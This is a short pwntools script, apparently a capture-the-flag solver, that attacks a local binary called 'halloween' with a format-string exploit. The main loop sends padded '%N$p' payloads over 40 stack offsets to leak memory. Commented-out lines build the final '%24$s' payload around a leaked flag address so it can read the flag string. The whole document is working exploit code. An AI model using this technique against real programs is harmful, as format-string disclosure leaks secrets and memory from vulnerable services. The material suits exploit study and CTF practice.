from pwn import *

p = process("./binaries/halloween")

context.log_level = "error"
for i in range(40):
	p = process("./binaries/halloween")
	p.recvuntil(b'@')
	flag_addr  = p.recvline().strip().split(b' ')[0]
	payload = b'.' * (0x100 - 0x80) + f'%{i}$p...AAAABBBB'.ljust(16, 'h').encode()
	p.sendline(payload);
	p.recvuntil(b'\n\n')
	print(f'{i} '.encode() + p.recv(4096))
	p.close()

# p.recvuntil(b'@')
# ext = p.recvline().strip().split(b' ')[0]
# print(ext)
# flag = int(ext, 16)
# payload = b'.' * (0x100 - 0x80) + f'%24$s...AAAABBBB'.ljust(8).encode() + p64(flag)
# p.sendline(payload);
# p.interactive()

# ................................................................................................................................%22$pAAAABBBB...